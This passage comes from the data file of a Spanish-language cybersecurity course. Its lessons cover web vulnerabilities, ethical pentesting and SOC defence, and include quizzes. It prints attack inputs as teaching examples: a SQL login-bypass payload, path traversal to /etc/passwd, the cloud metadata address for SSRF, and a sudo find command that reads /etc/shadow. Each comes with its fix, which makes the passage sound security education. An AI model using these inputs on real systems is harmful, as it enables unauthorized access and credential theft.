<p>Porque el contexto de salida decide qué es peligroso. Dentro de un atributo como <code>href</code>, <code>javascript:alert(1)</code> se ejecuta sin un solo signo &lt;. Dentro de un bloque de JavaScript basta una comilla. Validar ayuda, pero la defensa principal es escapar en el momento de mostrar, según dónde va el dato.</p></details>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en la pestaña <i>Comentarios</i> publica un comentario con una etiqueta que ejecute código y mira el HTML que la página manda. Luego activa «Escapar la salida» y repite. El laboratorio nunca ejecuta el código: te dice qué pasaría.</div>

<h3 class="prof">Cómo trabaja quien prueba una web</h3>
<ol>
<li><b>Mapear</b>: recorrer la aplicación y anotar cada página, formulario, parámetro y API.</li>
<li><b>Interceptar</b>: con un proxy de interceptación entre el navegador y el servidor, ver y modificar cada petición.</li>
<li><b>Probar cada entrada</b>: comillas, etiquetas HTML, números negativos, identificadores ajenos, campos vacíos.</li>
<li><b>Confirmar sin dañar</b>: demostrar el fallo con el mínimo impacto (leer un dato de prueba, no borrar tablas).</li>
<li><b>Reportar</b>: qué, dónde, cómo reproducirlo, qué tan grave es y cómo arreglarlo.</li>
</ol>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>Todo lo que manda el navegador lo controla el usuario: la seguridad se decide en el servidor.</li><li>Quien tiene tu cookie de sesión es tú: HttpOnly, Secure y SameSite.</li><li>Inyección SQL = datos que se vuelven código; se arregla con consultas preparadas.</li><li>XSS = JavaScript inyectado en el navegador de otros; se arregla escapando la salida y con CSP.</li><li>Un error técnico visible ya es una pista para el atacante.</li></ul></div>`,
    formulas: [["Payload clásico de inyección", "usuario: admin' --   →   … WHERE usuario = 'admin' -- ' AND clave = …"], ["Escapado HTML mínimo", "&amp; → &amp;amp; · &lt; → &amp;lt; · &gt; → &amp;gt; · \" → &amp;quot; · ' → &amp;#39;"], ["Cookie de sesión segura", "Set-Cookie: sesion=…; HttpOnly; Secure; SameSite=Lax; Path=/"]],
    ejemplo: `<p><b>Corregir un buscador vulnerable a inyección SQL y a XSS reflejado.</b></p>
<pre>// Vulnerable
const q = req.query.q;
db.query("SELECT nombre FROM productos WHERE nombre LIKE '%" + q + "%'");
res.send("&lt;h2&gt;Resultados para " + q + "&lt;/h2&gt;");

// Corregido
const q = String(req.query.q || "").slice(0, 100);
db.query("SELECT nombre FROM productos WHERE nombre LIKE ?", ["%" + q + "%"]);
res.send("&lt;h2&gt;Resultados para " + escaparHTML(q) + "&lt;/h2&gt;");</pre>
<p>La primera corrección (parámetro <code>?</code>) cierra la inyección SQL. La segunda (<code>escaparHTML</code>) evita que <code>?q=&lt;script&gt;…</code> se ejecute en la página de resultados. Además se limita la longitud y se agrega el encabezado <code>Content-Security-Policy: script-src 'self'</code>.</p>`,
    error: "Proteger la aplicación solo con validaciones en JavaScript del navegador: el atacante las salta mandando la petición directamente con un proxy o con la consola.",
    quiz: [
      { q: "¿Qué código HTTP significa «prohibido»?", o: ["403", "200", "404", "302"], a: 0, d: 1, e: "401 significa que falta autenticarse; 403, que aunque estés autenticado no tienes permiso." },
      { q: "¿Qué hace el atributo HttpOnly en una cookie?", o: ["Impide que JavaScript la lea", "Obliga a usar HTTP en vez de HTTPS", "Hace que caduque al cerrar el navegador", "La cifra"], a: 0, d: 1, e: "Así un XSS no puede robar la sesión directamente." },
      { q: "¿Cuál es la defensa correcta contra la inyección SQL?", o: ["Consultas preparadas (parametrizadas)", "Borrar las comillas de la entrada", "Ocultar los mensajes de error", "Usar POST en lugar de GET"], a: 0, d: 1, e: "Las otras ayudan como capas extra, pero no la resuelven." },
      { q: "En un login vulnerable escribes «admin' -- ». ¿Para qué sirven las dos rayas?", o: ["Comentan el resto de la consulta, incluida la condición de la contraseña", "Restan dos al ID del usuario", "Separan el usuario de la contraseña", "Cierran la conexión con la base de datos"], a: 0, d: 2, e: "En MySQL también se usa #." },
      { q: "¿Qué tipo de XSS se guarda en el servidor y afecta a todos los que ven la página?", o: ["Almacenado", "Reflejado", "Basado en DOM", "A ciegas"], a: 0, d: 2, e: "Por ejemplo, un comentario o un nombre de perfil." },
      { q: "¿Qué protege la cookie con el atributo SameSite?", o: ["Que no se envíe en peticiones que vienen de otros sitios", "Que solo se use en el mismo equipo", "Que no se pueda copiar", "Que dure lo mismo en todos los navegadores"], a: 0, d: 2, e: "Es una defensa importante contra el CSRF." },
      { q: "¿Qué es una inyección SQL «a ciegas»?", o: ["La página no muestra datos, pero se deducen por respuestas o tiempos distintos", "Una inyección sin usar comillas", "Una inyección en una base de datos apagada", "Una inyección que no funciona"], a: 0, d: 3, e: "El atacante hace preguntas de sí o no, una por una." },
      { q: "¿Qué encabezado le dice al navegador de qué orígenes puede cargar scripts?", o: ["Content-Security-Policy", "Set-Cookie", "Location", "Accept-Language"], a: 0, d: 3, e: "Bien configurado, frena muchos XSS aunque haya una inyección." },
      { q: "¿Por qué elemento.textContent = dato es más seguro que elemento.innerHTML = dato?", o: ["textContent trata el dato como texto y nunca lo interpreta como HTML", "textContent cifra el dato", "innerHTML es más lento", "Son igual de seguros"], a: 0, d: 4, e: "Con innerHTML una etiqueta inyectada se convierte en HTML real." },
    ],
  },

  {
    id: "m54", fase: 8, icono: "🚪", titulo: "Seguridad web II: autenticación, control de acceso y más",
    resumen: "Ataques a contraseñas y cómo los frena la verificación en dos pasos; control de acceso roto e IDOR; CSRF, SSRF, recorrido de rutas y subida de archivos; y una lista de defensas para cualquier aplicación.",
    lab: "web",
    teoria: `
<p>Después de la inyección, los fallos más graves y frecuentes en la web son de <b>lógica</b>: la aplicación funciona, pero deja que alguien entre como otro o vea lo que no le toca. No hacen falta caracteres raros: basta cambiar un número o reenviar una petición.</p>

<h3 class="prof">Autenticación: probar quién eres</h3>
<p>Hay tres tipos de <b>factores</b>:</p>
<ul>
<li>Algo que <b>sabes</b>: contraseña, PIN.</li>
<li>Algo que <b>tienes</b>: el teléfono con una app de códigos, una llave física de seguridad.</li>
<li>Algo que <b>eres</b>: huella, rostro.</li>
</ul>
<p>La <b>verificación en dos pasos</b> (MFA o 2FA) combina factores de tipos distintos. Dos contraseñas siguen siendo un solo factor. Con MFA, una contraseña robada ya no alcanza. No todos los segundos factores valen igual: el SMS se puede interceptar o robar con un cambio de chip (<i>SIM swapping</i>); los códigos de app son mejores; las <b>llaves de seguridad y las passkeys</b> (FIDO2) son las más fuertes porque además resisten el phishing: solo responden al dominio legítimo.</p>

<h3 class="prof">Cómo se atacan las contraseñas</h3>
<table class="t"><tr><th>Ataque</th><th>Cómo funciona</th><th>Defensa</th></tr>
<tr><td>Fuerza bruta</td><td>Probar todas las combinaciones contra una cuenta</td><td>Bloqueo o espera creciente tras varios fallos, CAPTCHA</td></tr>
<tr><td>Diccionario</td><td>Probar las contraseñas más comunes</td><td>Prohibir contraseñas de listas conocidas</td></tr>
<tr><td><i>Password spraying</i></td><td>Una sola contraseña común («Verano2026!») contra miles de cuentas, para no activar bloqueos</td><td>Detección por IP y patrón, MFA</td></tr>
<tr><td>Relleno de credenciales</td><td>Usar pares usuario-contraseña filtrados de otro sitio, porque la gente los repite</td><td>MFA, aviso de contraseñas filtradas, no reutilizar</td></tr>
<tr><td>Phishing</td><td>Una página falsa pide la contraseña</td><td>Passkeys o llaves FIDO2, capacitación</td></tr></table>
<p>Recomendaciones actuales (NIST SP 800-63B): priorizar la <b>longitud</b> (mínimo 8, mejor 15 o más), permitir frases largas y todos los caracteres, revisar contra listas de contraseñas filtradas y <b>no</b> obligar a cambiarlas cada cierto tiempo sin motivo. Para la persona, la recomendación es un <b>gestor de contraseñas</b> y una contraseña distinta para cada sitio.</p>
<details class="pensar"><summary>🤔 Piensa: un sistema bloquea la cuenta tras 5 intentos fallidos. ¿Qué ataque de esta tabla no detiene?</summary>
<p>El <b>password spraying</b>: el atacante prueba una o dos contraseñas por cuenta y nunca llega a 5 fallos en ninguna. Tampoco frena el relleno de credenciales, que acierta al primer intento cuando la persona reutilizó su contraseña. Para eso hace falta MFA y vigilar patrones a nivel de todo el sistema.</p></details>

<h3 class="prof">Control de acceso roto: el número uno</h3>
<p>Autenticar es saber quién eres; <b>autorizar</b> es decidir qué puedes hacer. El control de acceso roto ocupa el primer lugar del OWASP Top 10. Sus formas más comunes:</p>
<ul>
<li><b>IDOR</b> (referencia directa insegura a objetos): la URL <code>/api/facturas?id=1001</code> muestra tu factura; cambias a <code>1002</code> y ves la de otra persona, porque el servidor solo comprobó que hubieras iniciado sesión, no que la factura fuera tuya.</li>
<li><b>Escalada vertical</b>: un usuario normal llega a funciones de administrador, por ejemplo entrando directo a <code>/admin</code>, que no aparece en el menú pero tampoco está protegido.</li>
<li><b>Manipular parámetros</b>: cambiar <code>rol=cliente</code> por <code>rol=admin</code> en una petición, o el precio de un producto en el carrito.</li>
</ul>
<p>La defensa es una sola regla, aplicada siempre en el servidor: <b>en cada petición, comprobar que este usuario tiene permiso sobre este recurso concreto</b>. Denegar por defecto. Usar identificadores difíciles de adivinar ayuda, pero no reemplaza la comprobación.</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en la pestaña <i>Facturas</i> cambia el número de la petición y lee una factura ajena. Después activa «Comprobar el dueño en el servidor» y verás un 403.</div>

<h3 class="prof">CSRF: que tu navegador haga cosas sin que lo sepas</h3>
<p>Estás con la sesión abierta en tu banco y visitas otra página que contiene un formulario invisible que se envía solo a <code>banco.hn/transferir</code>. Tu navegador manda la petición <b>con tu cookie</b>, y el banco cree que la pediste tú. Eso es la <b>falsificación de peticiones entre sitios</b> (CSRF).</p>
<p>Defensas: un <b>token anti-CSRF</b> aleatorio en cada formulario que el otro sitio no puede conocer, cookies con <b>SameSite</b>, y pedir confirmación (contraseña o MFA) para acciones delicadas.</p>

<h3 class="prof">SSRF: que el servidor haga las peticiones por ti</h3>
<p>Algunas aplicaciones descargan algo de una URL que les das: la foto de perfil desde un enlace, la vista previa de un sitio. Si no se controla, un atacante le pide al servidor que abra direcciones <b>internas</b> a las que él no llega: <code>http://localhost/admin</code>, <code>http://10.0.0.5:8080</code> o el servicio de metadatos de la nube (<code>http://169.254.169.254/</code>), que puede devolver credenciales. Eso es la <b>falsificación de peticiones del lado del servidor</b> (SSRF).</p>
<p>Defensa: una lista de destinos permitidos, bloquear rangos privados y de enlace local, no seguir redirecciones a ciegas y segmentar la red para que el servidor web no alcance lo que no necesita.</p>
<details class="pensar"><summary>🤔 Piensa: ¿por qué el SSRF es especialmente grave en servidores alojados en la nube?</summary>
<p>Porque los proveedores de nube exponen un servicio de <b>metadatos</b> en una IP de enlace local (169.254.169.254) que solo responde desde dentro de la máquina. Puede entregar credenciales temporales con permisos sobre otros recursos de la cuenta. Un SSRF convierte una vista previa de enlaces en un robo de credenciales de la nube.</p></details>

<h3 class="prof">Recorrido de rutas y subida de archivos</h3>
<p><b>Recorrido de rutas</b> (<i>path traversal</i>): si la app muestra archivos con <code>/descargar?archivo=manual.pdf</code>, un atacante prueba <code>../../../../etc/passwd</code>. Cada <code>../</code> sube una carpeta, y puede terminar leyendo archivos del sistema. Defensa: no usar rutas que vienen del usuario; usar identificadores y una lista de archivos permitidos, y comprobar que la ruta final quede dentro de la carpeta prevista.</p>
<p><b>Subida de archivos</b>: si una web acepta «fotos» y no comprueba qué son, alguien sube <code>foto.php</code> con código, lo abre en el navegador y el servidor lo ejecuta. Defensa: comprobar el tipo real del contenido, renombrar los archivos, guardarlos fuera de la carpeta pública o en otro dominio, y nunca ejecutarlos.</p>

<h3 class="prof">Configuración y componentes</h3>
<ul>
<li><b>Cuentas por defecto</b> (<code>admin / admin</code>) y paneles de administración expuestos.</li>
<li><b>Mensajes de error detallados</b> que revelan rutas, versiones o consultas SQL.</li>
<li><b>Archivos olvidados</b>: copias <code>.bak</code>, carpetas <code>.git</code>, archivos <code>.env</code> con contraseñas publicados por error.</li>
<li><b>Bibliotecas desactualizadas</b> con vulnerabilidades conocidas. Herramientas de análisis de dependencias avisan cuando una tiene un fallo publicado.</li>
<li><b>Encabezados de seguridad</b> que faltan: <code>Strict-Transport-Security</code>, <code>Content-Security-Policy</code>, <code>X-Content-Type-Options: nosniff</code>.</li>
</ul>

<h3 class="prof">Lista de chequeo para cualquier aplicación web</h3>
<table class="t"><tr><th>Área</th><th>Qué comprobar</th></tr>
<tr><td>Entradas</td><td>Consultas preparadas, validar formato y longitud en el servidor</td></tr>
<tr><td>Salidas</td><td>Escapado según el contexto, CSP</td></tr>
<tr><td>Autenticación</td><td>MFA, hash lento con sal, límite de intentos, aviso de contraseñas filtradas</td></tr>
<tr><td>Sesiones</td><td>Cookies HttpOnly, Secure y SameSite; caducidad; cerrar sesión de verdad</td></tr>
<tr><td>Autorización</td><td>Comprobar dueño y rol en cada petición; denegar por defecto</td></tr>
<tr><td>Transporte</td><td>HTTPS en todo, HSTS</td></tr>
<tr><td>Registro</td><td>Guardar inicios de sesión, fallos y cambios importantes, sin guardar contraseñas</td></tr></table>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>MFA convierte una contraseña robada en algo casi inútil; las passkeys resisten el phishing.</li><li>Autenticar no es autorizar: comprueba el dueño de cada recurso en cada petición.</li><li>IDOR = cambiar un número y ver datos ajenos.</li><li>CSRF usa tu navegador; SSRF usa el servidor.</li><li>Archivos olvidados, errores detallados y bibliotecas viejas también son vulnerabilidades.</li></ul></div>`,
    formulas: [["Factores de autenticación", "algo que sabes · algo que tienes · algo que eres (MFA = dos tipos distintos)"], ["Contraseña según NIST SP 800-63B", "mínimo 8 (15 sin MFA), máximo ≥ 64, revisar contra listas filtradas, sin cambios forzados periódicos"], ["Regla de autorización", "permitido ⇔ usuario autenticado ∧ dueño(recurso) = usuario ∨ rol tiene permiso"]],
    ejemplo: `<p><b>Corregir una API con IDOR.</b></p>
<pre>// Vulnerable: solo exige haber iniciado sesión
app.get("/api/facturas/:id", requiereSesion, async (req, res) =&gt; {
  res.json(await db.factura(req.params.id));
});

// Corregido: la factura debe ser del usuario de la sesión
app.get("/api/facturas/:id", requiereSesion, async (req, res) =&gt; {
  const f = await db.factura(req.params.id);
  if (!f || f.duenoId !== req.usuario.id) return res.status(404).end();
  res.json(f);
});</pre>
<p>Se responde 404 en lugar de 403 para no confirmar que la factura existe. La comprobación va en el servidor y en cada ruta que devuelva datos de un usuario, no solo en esta.</p>`,
    error: "Esconder un botón o un enlace en la interfaz y creer que eso protege la función: si la ruta del servidor no comprueba permisos, cualquiera la llama directamente.",
    quiz: [
      { q: "¿Cuál de estas combinaciones es de verdad autenticación de dos factores?", o: ["Contraseña y un código de una app en el teléfono", "Contraseña y PIN", "Dos contraseñas distintas", "Contraseña y pregunta de seguridad"], a: 0, d: 1, e: "Hacen falta factores de tipos distintos." },
      { q: "Cambias ?id=1001 por ?id=1002 y ves la factura de otra persona. ¿Qué fallo es?", o: ["IDOR (control de acceso roto)", "Inyección SQL", "XSS", "CSRF"], a: 0, d: 1, e: "El servidor no comprueba que el recurso sea tuyo." },
      { q: "¿Qué ataque usa pares usuario-contraseña filtrados de otro sitio?", o: ["Relleno de credenciales", "Fuerza bruta", "Path traversal", "SSRF"], a: 0, d: 1, e: "Funciona porque la gente reutiliza contraseñas." },
      { q: "¿Cuál es la principal defensa contra el CSRF?", o: ["Un token anti-CSRF por formulario y cookies SameSite", "Escapar la salida HTML", "Consultas preparadas", "Cifrar la base de datos"], a: 0, d: 2, e: "El sitio atacante no puede conocer el token." },
      { q: "¿Qué busca un atacante al escribir ../../../../etc/passwd en un parámetro?", o: ["Leer un archivo del sistema fuera de la carpeta prevista", "Inyectar SQL", "Robar la cookie", "Escanear puertos"], a: 0, d: 2, e: "Cada ../ sube una carpeta." },
      { q: "¿Qué segundo factor resiste mejor el phishing?", o: ["Una llave de seguridad o passkey (FIDO2)", "Un código por SMS", "Un código por correo", "Una pregunta de seguridad"], a: 0, d: 2, e: "Solo responde al dominio legítimo, así que una página falsa no obtiene nada útil." },
      { q: "Una app descarga imágenes de cualquier URL que le des. ¿Qué ataque permite si no se controla?", o: ["SSRF: hacer que el servidor pida direcciones internas", "XSS almacenado", "Fuerza bruta", "Salto de VLAN"], a: 0, d: 3, e: "Puede alcanzar servicios internos o los metadatos de la nube." },
      { q: "¿Por qué el password spraying evade el bloqueo tras 5 intentos fallidos?", o: ["Prueba muy pocas contraseñas por cuenta, pero en miles de cuentas", "Usa contraseñas cifradas", "Ataca desde dentro de la red", "Desactiva el bloqueo"], a: 0, d: 3, e: "Se detecta mirando patrones de todo el sistema." },
      { q: "En una API con IDOR corregida, ¿por qué puede ser mejor responder 404 que 403 a una factura ajena?", o: ["Para no confirmar que ese recurso existe", "Porque 403 no existe en HTTP", "Porque 404 es más rápido", "Para que el navegador reintente"], a: 0, d: 4, e: "Un 403 le dice al atacante que el ID es válido." },
    ],
  },

  {
    id: "m55", fase: 8, icono: "🎯", titulo: "Hacking ético y pruebas de penetración",
    resumen: "Tipos de prueba y su marco legal, la metodología paso a paso, vulnerabilidades públicas (CVE) y su gravedad (CVSS), la escalada de privilegios en Linux, los retos de banderas para practicar y cómo escribir un buen reporte.",
    lab: "ctf",
    teoria: `
<p>Una <b>prueba de penetración</b> (<i>pentest</i>) es un ataque simulado, autorizado y controlado, para descubrir los fallos antes que un delincuente. La diferencia con un ataque real no está en las técnicas, sino en tres cosas: <b>permiso</b>, <b>alcance</b> y <b>reporte</b>.</p>

<h3 class="prof">Antes de tocar nada: el acuerdo</h3>
<p>Ningún pentest empieza sin un documento firmado por quien tiene autoridad sobre los sistemas. Ese documento (las <b>reglas de enfrentamiento</b>) dice:</p>
<ul>
<li><b>Alcance</b>: qué IP, dominios y aplicaciones se pueden probar, y cuáles no.</li>
<li><b>Ventana</b>: fechas y horas permitidas.</li>
<li><b>Técnicas prohibidas</b>: por ejemplo, denegación de servicio o phishing a empleados.</li>
<li><b>Contactos</b> para emergencias y qué hacer si se encuentra algo crítico o datos personales.</li>
<li><b>Confidencialidad</b> de los hallazgos.</li>
</ul>
<p>Si un sistema no está en el alcance, no se toca, aunque esté a un clic. Si en medio de la prueba aparece evidencia de un ataque real en curso, se detiene la prueba y se avisa.</p>

<h3 class="prof">Tipos de prueba</h3>
<table class="t"><tr><th>Tipo</th><th>Qué sabe el pentester</th><th>Simula a</th></tr>
<tr><td><b>Caja negra</b></td><td>Nada, solo el nombre de la empresa o una URL</td><td>Un atacante externo</td></tr>
<tr><td><b>Caja gris</b></td><td>Una cuenta de usuario normal, algo de documentación</td><td>Un cliente o empleado malicioso</td></tr>
<tr><td><b>Caja blanca</b></td><td>Código fuente, diagramas, credenciales de administrador</td><td>Una revisión a fondo con el máximo de cobertura</td></tr></table>
<p>También se distingue por el objetivo: red externa, red interna, aplicación web, aplicación móvil, Wi-Fi, ingeniería social o físico. Un <b>análisis de vulnerabilidades</b> (pasar un escáner automático y listar lo que encuentra) no es lo mismo que un pentest: en el pentest una persona confirma, combina fallos y demuestra el impacto real. En los ejercicios de <b>equipo rojo</b> se simula una campaña completa de un adversario durante semanas, y el <b>equipo azul</b> intenta detectarla.</p>

<h3 class="prof">La metodología, paso a paso</h3>
<ol>
<li><b>Planificación y alcance</b>: el acuerdo anterior.</li>
<li><b>Reconocimiento</b>: OSINT y descubrimiento de equipos.</li>
<li><b>Escaneo y enumeración</b>: puertos, servicios, versiones, usuarios, recursos compartidos, directorios web.</li>
<li><b>Análisis de vulnerabilidades</b>: cruzar las versiones encontradas con fallos conocidos y probar configuraciones débiles.</li>
<li><b>Explotación</b>: confirmar el fallo y obtener acceso, con el mínimo impacto.</li>
<li><b>Post-explotación</b>: escalada de privilegios, movimiento lateral controlado y demostrar a qué datos se llega.</li>
<li><b>Limpieza</b>: borrar cuentas, archivos y herramientas que se dejaron.</li>
<li><b>Reporte</b>: lo que de verdad paga el cliente.</li>
</ol>
<p>Metodologías públicas como el <b>PTES</b>, la guía de pruebas de OWASP o el NIST SP 800-115 describen estas fases en detalle.</p>

<h3 class="prof">CVE y CVSS: el idioma común de las vulnerabilidades</h3>
<p>Cuando se descubre un fallo en un programa público, recibe un identificador <b>CVE</b> (por ejemplo <code>CVE-2021-44228</code>, el famoso Log4Shell). Así todos hablan del mismo fallo. Su gravedad se mide con <b>CVSS</b>, una puntuación de 0 a 10 que considera, entre otras cosas, si se ataca por red o hace falta acceso local, si requiere una cuenta, si la víctima tiene que hacer algo y cuánto afecta a la confidencialidad, la integridad y la disponibilidad.</p>
<table class="t"><tr><th>CVSS</th><th>Gravedad</th></tr>
<tr><td>0,1 – 3,9</td><td>Baja</td></tr>
<tr><td>4,0 – 6,9</td><td>Media</td></tr>
<tr><td>7,0 – 8,9</td><td>Alta</td></tr>
<tr><td>9,0 – 10</td><td>Crítica</td></tr></table>
<p>La puntuación es una guía, no la última palabra: un fallo «medio» en el servidor que guarda los datos de todos los clientes puede ser más urgente que uno «crítico» en un equipo de pruebas aislado. Por eso se combina con el contexto y con señales de si ya se está explotando activamente.</p>

<h3 class="prof">Escalada de privilegios en Linux: qué se revisa</h3>
<p>Entrar como un usuario común es solo la mitad. Para llegar a root, el pentester revisa sistemáticamente:</p>
<table class="t"><tr><th>Qué revisar</th><th>Comando</th><th>Por qué</th></tr>
<tr><td>Permisos de sudo</td><td><code>sudo -l</code></td><td>Un programa permitido que ejecute comandos da root</td></tr>
<tr><td>Binarios con SUID</td><td><code>find / -perm -4000 2&gt;/dev/null</code></td><td>Uno inusual puede leer o ejecutar como su dueño</td></tr>
<tr><td>Contraseñas en archivos</td><td><code>grep -ri "pass" /etc /var/www 2&gt;/dev/null</code></td><td>Copias de configuración, scripts, historiales</td></tr>
<tr><td>Tareas programadas</td><td><code>cat /etc/crontab</code></td><td>Un script de root que cualquiera puede editar</td></tr>
<tr><td>Versión del sistema</td><td><code>uname -a</code></td><td>Núcleos viejos con fallos públicos</td></tr>
<tr><td>Servicios internos</td><td><code>ss -tulpn</code></td><td>Una base de datos que solo escucha en localhost</td></tr></table>
<p>Existen catálogos públicos que explican, programa por programa, cómo se abusa de cada binario si se permite con sudo o tiene SUID. Para el defensor, la lección es la misma lista al revés: revisar sudoers, quitar SUID innecesarios, no dejar contraseñas en archivos y actualizar.</p>
<details class="pensar"><summary>🤔 Piensa: en una máquina encuentras un script <code>/opt/respaldo.sh</code> que root ejecuta cada 5 minutos desde cron, y tu usuario puede escribir en él. ¿Qué significa?</summary>
<p>Que tienes un camino a root: lo que agregues a ese script se ejecutará con los permisos de root en menos de 5 minutos. En un pentest se demuestra con algo inofensivo (por ejemplo, que el script cree un archivo de prueba con el resultado de <code>id</code>) y se reporta. La corrección: que solo root pueda escribir en scripts que root ejecuta.</p></details>
<div class="lab-box"><b>🧪 En el laboratorio:</b> el <i>Reto de banderas</i> recorre exactamente esta lista: busca archivos con información sensible, revisa <code>sudo -l</code> y encuentra el binario con SUID que no debería estar ahí.</div>

<h3 class="prof">Practicar: retos de banderas (CTF)</h3>
<p>Los <b>CTF</b> (<i>capture the flag</i>) son retos donde hay que encontrar un texto secreto, la «bandera», escondido en una máquina, una web, un archivo o un mensaje cifrado. Son la forma legal y divertida de practicar. Las categorías típicas:</p>
<ul>
<li><b>Web</b>: inyecciones, control de acceso, sesiones.</li>
<li><b>Criptografía</b>: romper cifrados débiles o mal usados.</li>
<li><b>Forense</b>: buscar pistas en capturas de tráfico, imágenes de disco o registros.</li>
<li><b>Reversing</b>: entender qué hace un programa sin su código fuente.</li>
<li><b>Explotación binaria</b>: fallos de memoria en programas.</li>
<li><b>Máquinas completas</b> («boot to root»): reconocimiento, acceso inicial y escalada hasta root.</li>
</ul>
<p>Para montar un laboratorio propio basta una computadora con un programa de máquinas virtuales, una distribución Linux para ataque y máquinas intencionalmente vulnerables descargadas para practicar en una red aislada. Las plataformas de práctica en línea ofrecen salas guiadas para principiantes y rutas por especialidad.</p>
<p>Un consejo de quienes ya recorrieron el camino: <b>toma notas de todo</b> (comandos, errores, lo que funcionó) y escribe un pequeño informe de cada reto. Ese hábito es exactamente lo que se hace en el trabajo y se convierte en tu portafolio.</p>

<h3 class="prof">El reporte: donde se gana o se pierde el trabajo</h3>
<p>Un pentest sin un buen reporte no sirve. Su estructura típica:</p>
<ol>
<li><b>Resumen ejecutivo</b>: una página, sin jerga, para la gerencia. Qué se probó, el riesgo general y las 3 acciones más urgentes.</li>
<li><b>Alcance y metodología</b>.</li>
<li><b>Hallazgos</b>, del más grave al menos grave. Cada uno con: título, gravedad, sistemas afectados, descripción, <b>pasos para reproducirlo</b>, evidencia (capturas, peticiones), impacto y <b>recomendación concreta</b>.</li>
<li><b>Anexos</b>: listas de puertos, herramientas usadas.</li>
</ol>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>Sin autorización por escrito y alcance definido, no es un pentest.</li><li>Fases: alcance, reconocimiento, escaneo, vulnerabilidades, explotación, post-explotación, limpieza y reporte.</li><li>CVE identifica el fallo; CVSS mide su gravedad de 0 a 10.</li><li>Escalada en Linux: sudo -l, SUID, contraseñas en archivos, cron, núcleo.</li><li>Los CTF y los laboratorios propios son la forma legal de practicar.</li></ul></div>`,
    formulas: [["Rangos de CVSS", "baja 0,1–3,9 · media 4,0–6,9 · alta 7,0–8,9 · crítica 9,0–10"], ["Formato de un CVE", "CVE-AAAA-NNNNN  (año de registro y número)"], ["Priorizar hallazgos", "prioridad ≈ gravedad (CVSS) × valor del activo × exposición (¿llega Internet?)"]],
    ejemplo: `<p><b>Un hallazgo bien escrito.</b></p>
<table class="t"><tr><th>Campo</th><th>Contenido</th></tr>
<tr><td>Título</td><td>Escalada a root por sudo mal configurado en srv-web</td></tr>
<tr><td>Gravedad</td><td>Alta (CVSS 7,8: acceso local, requiere una cuenta, impacto total)</td></tr>
<tr><td>Descripción</td><td>El usuario <code>soporte</code> puede ejecutar <code>/usr/bin/find</code> como root sin contraseña. find permite ejecutar otros comandos con <code>-exec</code>.</td></tr>
<tr><td>Reproducción</td><td>1. Iniciar sesión como soporte. 2. <code>sudo -l</code>. 3. <code>sudo find /etc/shadow -exec cat {} \\;</code> muestra el archivo de hashes.</td></tr>
<tr><td>Impacto</td><td>Cualquier persona con la cuenta de soporte, o un malware en ella, obtiene control total del servidor.</td></tr>
<tr><td>Recomendación</td><td>Quitar esa regla de sudoers. Si soporte necesita buscar archivos, darle solo lectura sobre las carpetas necesarias.</td></tr></table>`,
    error: "Probar un sistema «porque estaba ahí» fuera del alcance acordado, o seguir explotando un fallo después de demostrarlo: además de ilegal, puede tumbar un servicio en producción.",
    quiz: [
      { q: "¿Qué documento debe existir antes de empezar un pentest?", o: ["Una autorización por escrito con alcance y reglas", "Una lista de herramientas", "Un certificado del pentester", "Una copia del código fuente"], a: 0, d: 1, e: "Sin autorización, las mismas acciones son un delito." },
      { q: "En una prueba de caja negra, ¿qué sabe el pentester?", o: ["Casi nada: simula un atacante externo", "Todo, incluido el código fuente", "Tiene una cuenta de usuario normal", "Solo la contraseña del administrador"], a: 0, d: 1, e: "Con cuenta de usuario sería caja gris." },
      { q: "¿Qué es un CVE?", o: ["Un identificador público de una vulnerabilidad concreta", "Una puntuación de gravedad", "Un tipo de malware", "Una herramienta de escaneo"], a: 0, d: 1, e: "La gravedad se mide con CVSS." },
      { q: "Un hallazgo tiene CVSS 9,3. ¿Qué gravedad es?", o: ["Crítica", "Alta", "Media", "Baja"], a: 0, d: 2, e: "Crítica es de 9,0 a 10." },
      { q: "¿Qué diferencia un análisis de vulnerabilidades de un pentest?", o: ["En el pentest una persona confirma, combina fallos y demuestra el impacto", "El análisis es manual y el pentest automático", "No hay diferencia", "El pentest solo revisa contraseñas"], a: 0, d: 2, e: "El escáner lista posibles fallos; el pentester demuestra cuáles son reales." },
      { q: "¿Cuál es el primer comando para ver qué puedes ejecutar como root en Linux?", o: ["sudo -l", "whoami", "ls -la /root", "su root"], a: 0, d: 2, e: "Muestra las reglas de sudoers que aplican a tu usuario." },
      { q: "¿Qué sección del reporte está pensada para la gerencia?", o: ["El resumen ejecutivo", "Los anexos", "Los pasos de reproducción", "La lista de puertos"], a: 0, d: 3, e: "Va sin jerga y con las acciones más urgentes." },
      { q: "Root ejecuta cada 5 minutos un script que tu usuario puede editar. ¿Qué es?", o: ["Un camino de escalada de privilegios", "Una configuración segura", "Un ataque de denegación de servicio", "Un falso positivo"], a: 0, d: 3, e: "Lo que agregues se ejecutará como root." },
      { q: "¿Por qué un fallo con CVSS medio puede priorizarse antes que uno crítico?", o: ["Porque afecta a un activo más valioso y expuesto a Internet", "Porque es más fácil de arreglar", "Porque CVSS no sirve", "Nunca se debe hacer"], a: 0, d: 4, e: "La puntuación se combina con el contexto del negocio." },
    ],
  },

  {
    id: "m56", fase: 8, icono: "🛰️", titulo: "Defensa: SOC, detección y respuesta a incidentes",
    resumen: "Cómo trabaja un centro de operaciones de seguridad, qué registros mirar, SIEM y EDR, malware y phishing, el ciclo de respuesta a incidentes, nociones de forense y cómo empezar una carrera en el equipo azul.",
    lab: "ctf",
    teoria: `
<p>Atacar es emocionante, pero la mayoría de los empleos de ciberseguridad están en la <b>defensa</b>. El equipo azul asume que tarde o temprano alguien entrará y se prepara para <b>detectarlo rápido, contenerlo y recuperarse</b>. En defensa, el tiempo lo es todo: cuanto más tarda en descubrirse un intruso, más daño hace.</p>

<h3 class="prof">El SOC: los ojos de la organización</h3>
<p>Un <b>centro de operaciones de seguridad</b> (SOC) es el equipo que vigila las alertas las 24 horas. Suele organizarse por niveles:</p>
<table class="t"><tr><th>Nivel</th><th>Trabajo</th></tr>
<tr><td><b>Nivel 1</b> (triaje)</td><td>Revisa cada alerta, descarta los falsos positivos y escala lo real</td></tr>
<tr><td><b>Nivel 2</b> (investigación)</td><td>Analiza a fondo, determina el alcance y empieza la contención</td></tr>
